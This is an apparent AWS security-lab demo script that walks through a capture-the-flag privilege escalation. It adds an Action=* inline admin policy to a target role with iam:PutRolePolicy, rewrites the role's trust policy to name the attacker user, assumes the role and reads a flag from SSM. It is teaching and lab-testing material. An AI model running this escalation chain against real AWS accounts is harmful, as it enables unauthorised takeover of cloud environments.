#!/bin/bash

# Demo script for iam-putrolepolicy+iam-updateassumerolepolicy privilege escalation
# This scenario demonstrates how a user with iam:PutRolePolicy and iam:UpdateAssumeRolePolicy
# can add an inline admin policy to a role and update its trust policy to gain admin access


# Disable AWS CLI paging
export AWS_PAGER=""

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Dim color for command display
DIM='\033[2m'
CYAN='\033[0;36m'

# Track attack commands for summary
ATTACK_COMMANDS=()

# Display a command before executing it
show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

# Display AND record an attack command
show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

# Configuration
STARTING_USER="pl-prod-iam-021-to-admin-starting-user"
TARGET_ROLE="pl-prod-iam-021-to-admin-target-role"
INLINE_POLICY_NAME="admin-escalation"

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}iam:PutRolePolicy + iam:UpdateAssumeRolePolicy Privilege Escalation Demo${NC}"
echo -e "${GREEN}========================================${NC}\n"

# Step 1: Retrieve credentials and region from Terraform grouped outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd ../../../../../../..  # Navigate to root of terraform project

# Get the module output using the grouped output pattern
MODULE_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.single_account_privesc_one_hop_to_admin_iam_021_iam_putrolepolicy_iam_updateassumerolepolicy.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you've deployed this scenario with: terraform apply"
    exit 1
fi

# Extract credentials from the grouped output
STARTING_ACCESS_KEY_ID=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_access_key_id')
STARTING_SECRET_ACCESS_KEY=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_secret_access_key')

if [ "$STARTING_ACCESS_KEY_ID" == "null" ] || [ -z "$STARTING_ACCESS_KEY_ID" ]; then
    echo -e "${RED}Error: Could not extract credentials from terraform output${NC}"
    exit 1
fi

# Get region
AWS_REGION=$(terraform output -raw aws_region 2>/dev/null || echo "")

if [ -z "$AWS_REGION" ]; then
    echo -e "${YELLOW}Warning: Could not retrieve region from Terraform, defaulting to us-east-1${NC}"
    AWS_REGION="us-east-1"
fi

# Extract readonly credentials for observation/polling steps
READONLY_ACCESS_KEY=$(terraform output -raw prod_readonly_user_access_key_id 2>/dev/null)
READONLY_SECRET_KEY=$(terraform output -raw prod_readonly_user_secret_access_key 2>/dev/null)

if [ -z "$READONLY_ACCESS_KEY" ] || [ "$READONLY_ACCESS_KEY" == "null" ]; then
    echo -e "${RED}Error: Could not find readonly credentials in terraform output${NC}"
    exit 1
fi

echo "Retrieved access key for: $STARTING_USER"
echo "Access Key ID: ${STARTING_ACCESS_KEY_ID:0:10}..."
echo "ReadOnly Key ID: ${READONLY_ACCESS_KEY:0:10}..."
echo "Region: $AWS_REGION"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Navigate back to scenario directory
cd - > /dev/null

# Credential switching helpers
use_starting_creds() {
    export AWS_ACCESS_KEY_ID="$STARTING_ACCESS_KEY_ID"
    export AWS_SECRET_ACCESS_KEY="$STARTING_SECRET_ACCESS_KEY"
    unset AWS_SESSION_TOKEN
}
use_readonly_creds() {
    export AWS_ACCESS_KEY_ID="$READONLY_ACCESS_KEY"
    export AWS_SECRET_ACCESS_KEY="$READONLY_SECRET_KEY"
    unset AWS_SESSION_TOKEN
}

# Source demo permissions library for validation restriction
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../../../../../../../scripts/lib/demo_permissions.sh"

# Restrict helpful permissions during validation run
restrict_helpful_permissions "$SCRIPT_DIR/scenario.yaml"
setup_demo_restriction_trap "$SCRIPT_DIR/scenario.yaml"

# Step 2: Verify starting user identity
echo -e "${YELLOW}Step 2: Verifying starting user identity${NC}"
# [EXPLOIT] Verify starting user is who we expect
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

echo "Using region: $AWS_REGION"

show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
CURRENT_USER=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "Current identity: $CURRENT_USER"

if [[ ! $CURRENT_USER == *"$STARTING_USER"* ]]; then
    echo -e "${RED}Error: Not running as $STARTING_USER${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Verified starting user identity${NC}\n"

# [OBSERVATION] Step 3: Get account ID
echo -e "${YELLOW}Step 3: Getting account ID${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
show_cmd "ReadOnly" "aws sts get-caller-identity --query 'Account' --output text"
ACCOUNT_ID=$(aws sts get-caller-identity --query 'Account' --output text)
echo "Account ID: $ACCOUNT_ID"
echo -e "${GREEN}✓ Retrieved account ID${NC}\n"

# [EXPLOIT] Step 4: Check target role's current state (attacker reconnaissance using their own creds)
echo -e "${YELLOW}Step 4: Examining target role${NC}"
use_starting_creds
TARGET_ROLE_ARN="arn:aws:iam::$ACCOUNT_ID:role/$TARGET_ROLE"
echo "Target role: $TARGET_ROLE_ARN"
echo ""

echo "Current inline policies on target role:"
show_cmd "Attacker" "aws iam list-role-policies --role-name $TARGET_ROLE --query 'PolicyNames' --output text"
INLINE_POLICIES=$(aws iam list-role-policies \
    --role-name $TARGET_ROLE \
    --query 'PolicyNames' \
    --output text 2>/dev/null || echo "None")

if [ -z "$INLINE_POLICIES" ] || [ "$INLINE_POLICIES" == "None" ]; then
    echo "  (No inline policies)"
else
    echo "  $INLINE_POLICIES"
fi

echo ""
echo "Current trust policy:"
show_cmd "Attacker" "aws iam get-role --role-name $TARGET_ROLE --query 'Role.AssumeRolePolicyDocument' --output json"
CURRENT_TRUST_POLICY=$(aws iam get-role --role-name $TARGET_ROLE --query 'Role.AssumeRolePolicyDocument' --output json)
echo "$CURRENT_TRUST_POLICY" | jq '.'

# Save original trust policy for cleanup
echo "$CURRENT_TRUST_POLICY" > /tmp/original_trust_policy_iam-021.json
echo -e "${GREEN}✓ Saved original trust policy${NC}\n"

# [EXPLOIT] Step 5: Verify we cannot assume the target role yet
echo -e "${YELLOW}Step 5: Verifying we cannot assume target role yet${NC}"
use_starting_creds
echo "Note: We don't have sts:AssumeRole permission, but we'll try anyway..."
if aws sts assume-role --role-arn "$TARGET_ROLE_ARN" --role-session-name test-session &> /dev/null; then
    echo -e "${RED}⚠ Unexpectedly able to assume target role already${NC}"
else
    echo -e "${GREEN}✓ Confirmed: Cannot assume target role (as expected)${NC}"
fi
echo ""

# [EXPLOIT] Step 6: Confirm starting principal cannot read the SSM flag
# Negative test: the starting principal has no ssm:GetParameter. This replaces
# the old iam list-users check, which no longer fails once the
# situational-awareness recon baseline (iam:ListUsers) is attached.
echo -e "${YELLOW}Step 6: Confirming starting principal cannot read SSM flag (expect AccessDenied)${NC}"
FLAG_PARAM_NAME="/pathfinding-labs/flags/iam-021-to-admin"
use_starting_creds
show_cmd "Attacker" "aws ssm get-parameter --name $FLAG_PARAM_NAME --region $AWS_REGION"
PROVE_CANT_OUTPUT=$(aws ssm get-parameter --name "$FLAG_PARAM_NAME" --region "$AWS_REGION" 2>&1 || true)
echo "$PROVE_CANT_OUTPUT"
if echo "$PROVE_CANT_OUTPUT" | grep -q "AccessDenied\|is not authorized"; then
    echo -e "${GREEN}✓ Confirmed: Cannot read the CTF flag without escalating (as expected)${NC}"
else
    echo -e "${RED}ERROR: Starting principal read the SSM flag without escalating.${NC}"
    echo -e "${RED}Remove ssm:GetParameter from the starting principal's Terraform IAM policy.${NC}"
    exit 1
fi
echo ""

# [EXPLOIT] Step 7: Add inline admin policy to target role using PutRolePolicy
echo -e "${YELLOW}Step 7: Adding inline admin policy to target role${NC}"
use_starting_creds
echo "This is the first privilege escalation action!"
echo "Policy name: $INLINE_POLICY_NAME"
echo ""

# Create admin policy document
cat > /tmp/admin-escalation-policy.json << 'EOF'
{
    "Version": "2012-10-17",
    "Statement": [
        {
            "Effect": "Allow",
            "Action": "*",
            "Resource": "*"
        }
    ]
}
EOF

show_attack_cmd "Attacker" "aws iam put-role-policy --role-name $TARGET_ROLE --policy-name $INLINE_POLICY_NAME --policy-document file:///tmp/admin-escalation-policy.json"
aws iam put-role-policy \
    --role-name $TARGET_ROLE \
    --policy-name $INLINE_POLICY_NAME \
    --policy-document file:///tmp/admin-escalation-policy.json

echo -e "${GREEN}✓ Successfully added inline admin policy to target role${NC}\n"

# Clean up temp file
rm -f /tmp/admin-escalation-policy.json

# Wait for policy to propagate (15 seconds required for IAM changes)
echo -e "${YELLOW}Waiting 15 seconds for policy to propagate...${NC}"
sleep 15
echo -e "${GREEN}✓ Policy propagated${NC}\n"

# [OBSERVATION] Step 8: Verify inline policy was added
echo -e "${YELLOW}Step 8: Verifying inline policy addition${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
echo "Updated inline policies on target role:"
show_cmd "ReadOnly" "aws iam list-role-policies --role-name $TARGET_ROLE --query 'PolicyNames' --output text"
UPDATED_POLICIES=$(aws iam list-role-policies \
    --role-name $TARGET_ROLE \
    --query 'PolicyNames' \
    --output text)

if echo "$UPDATED_POLICIES" | grep -q "$INLINE_POLICY_NAME"; then
    echo "  $UPDATED_POLICIES"
    echo -e "${GREEN}✓ Inline policy '$INLINE_POLICY_NAME' is now attached${NC}\n"
else
    echo -e "${RED}✗ Failed to verify inline policy addition${NC}"
    exit 1
fi

# [EXPLOIT] Step 9: Update the trust policy to allow our user to assume it
echo -e "${YELLOW}Step 9: Exploiting iam:UpdateAssumeRolePolicy permission${NC}"
use_starting_creds
echo "This is the second privilege escalation action!"
echo "Modifying target role trust policy to allow $STARTING_USER to assume it..."

# Get our user ARN
show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
USER_ARN=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "Our user ARN: $USER_ARN"

NEW_TRUST_POLICY=$(cat <<EOF
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Principal": {
        "AWS": "$USER_ARN"
      },
      "Action": "sts:AssumeRole"
    }
  ]
}
EOF
)

echo -e "\nNew trust policy to be applied:"
echo "$NEW_TRUST_POLICY" | jq '.'

# Update the trust policy
show_attack_cmd "Attacker" "aws iam update-assume-role-policy --role-name $TARGET_ROLE --policy-document \"\$NEW_TRUST_POLICY\""
aws iam update-assume-role-policy \
    --role-name $TARGET_ROLE \
    --policy-document "$NEW_TRUST_POLICY"

echo -e "${GREEN}✓ Successfully updated trust policy!${NC}\n"

# Wait for IAM propagation (15 seconds required for IAM changes)
echo -e "${YELLOW}Waiting 15 seconds for IAM changes to propagate...${NC}"
sleep 15
echo -e "${GREEN}✓ IAM changes propagated${NC}\n"

# [OBSERVATION] Step 10: Verify the trust policy was updated
echo -e "${YELLOW}Step 10: Verifying trust policy modification${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
show_cmd "ReadOnly" "aws iam get-role --role-name $TARGET_ROLE --query 'Role.AssumeRolePolicyDocument' --output json"
UPDATED_TRUST_POLICY=$(aws iam get-role --role-name $TARGET_ROLE --query 'Role.AssumeRolePolicyDocument' --output json)
echo "Updated trust policy:"
echo "$UPDATED_TRUST_POLICY" | jq '.'
echo -e "${GREEN}✓ Trust policy successfully modified${NC}\n"

# [EXPLOIT] Step 11: Assume the target role (no explicit sts:AssumeRole permission needed!)
echo -e "${YELLOW}Step 11: Assuming the target admin role${NC}"
use_starting_creds
echo "Role ARN: $TARGET_ROLE_ARN"
echo ""
echo "Note: Even though we don't have explicit sts:AssumeRole permission,"
echo "      we can still assume the role because we're named in its trust policy!"
echo ""

show_attack_cmd "Attacker" "aws sts assume-role --role-arn \"$TARGET_ROLE_ARN\" --role-session-name admin-escalation-session --output json"
TARGET_CREDENTIALS=$(aws sts assume-role \
    --role-arn "$TARGET_ROLE_ARN" \
    --role-session-name admin-escalation-session \
    --output json)

# Switch to target role credentials (dynamic assumed-role credentials - do not use helpers)
export AWS_ACCESS_KEY_ID=$(echo "$TARGET_CREDENTIALS" | jq -r '.Credentials.AccessKeyId')
export AWS_SECRET_ACCESS_KEY=$(echo "$TARGET_CREDENTIALS" | jq -r '.Credentials.SecretAccessKey')
export AWS_SESSION_TOKEN=$(echo "$TARGET_CREDENTIALS" | jq -r '.Credentials.SessionToken')
# Keep region consistent
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

# Verify target role assumption
show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
TARGET_IDENTITY=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "New identity: $TARGET_IDENTITY"
echo -e "${GREEN}✓ Successfully assumed target admin role!${NC}\n"

# [EXPLOIT] Step 12: Escalation is proven by the CTF flag capture step below
echo -e "${YELLOW}Step 12: Escalation will be verified by capturing the CTF flag${NC}"
echo ""

# [EXPLOIT] Step 13: Capture the CTF flag
# We are still operating as the assumed target role session, which holds the admin inline policy.
# That policy grants Action=* on Resource=*, so ssm:GetParameter is available.
echo -e "${YELLOW}Step 13: Capturing CTF flag from SSM Parameter Store${NC}"
FLAG_PARAM_NAME="/pathfinding-labs/flags/iam-021-to-admin"
show_attack_cmd "Attacker (target role)" "aws ssm get-parameter --name $FLAG_PARAM_NAME --query 'Parameter.Value' --output text"
FLAG_VALUE=$(aws ssm get-parameter --region "$AWS_REGION" --name "$FLAG_PARAM_NAME" --query 'Parameter.Value' --output text 2>/dev/null)

if [ -n "$FLAG_VALUE" ] && [ "$FLAG_VALUE" != "None" ]; then
    echo -e "${GREEN}✓ Flag captured: ${FLAG_VALUE}${NC}"
else
    echo -e "${RED}✗ Failed to read flag from $FLAG_PARAM_NAME${NC}"
    exit 1
fi
echo ""

# Restore helpful permissions for manual exploration
restore_helpful_permissions "$SCRIPT_DIR/scenario.yaml"

# Final summary
echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. Started as: $STARTING_USER (no admin permissions, no sts:AssumeRole permission)"
echo "2. Used iam:PutRolePolicy to add inline admin policy '$INLINE_POLICY_NAME' to: $TARGET_ROLE"
echo "3. Used iam:UpdateAssumeRolePolicy to modify trust policy of: $TARGET_ROLE"
echo "4. Assumed the role without needing explicit sts:AssumeRole permission (named principal in trust)"
echo "5. Achieved: Full administrative access to the AWS account"
echo "6. Captured CTF flag from SSM Parameter Store: $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_USER → (PutRolePolicy) → $TARGET_ROLE (admin policy)"
echo "  → (UpdateAssumeRolePolicy) → $TARGET_ROLE trust"
echo "  → (AssumeRole) → Admin Access"
echo "  → (ssm:GetParameter) → CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

echo -e "\n${YELLOW}Attack Artifacts:${NC}"
echo "- Inline policy '$INLINE_POLICY_NAME' added to: $TARGET_ROLE"
echo "- Modified trust policy on: $TARGET_ROLE"

echo -e "\n${YELLOW}Key Learning:${NC}"
echo "When a principal is explicitly named in a role's trust policy,"
echo "they can assume that role WITHOUT needing explicit sts:AssumeRole permissions."
echo "This is because the trust policy itself grants the assumption capability."

echo -e "\n${RED}⚠ Warning: The target role now has admin permissions and a modified trust policy!${NC}"
echo -e "${YELLOW}To clean up and restore the original state:${NC}"
echo "  run plabs cleanup or use the plabs TUI/CLI"
echo ""

# Mark demo as active for plabs tracking
touch "$(dirname "$0")/.demo_active"
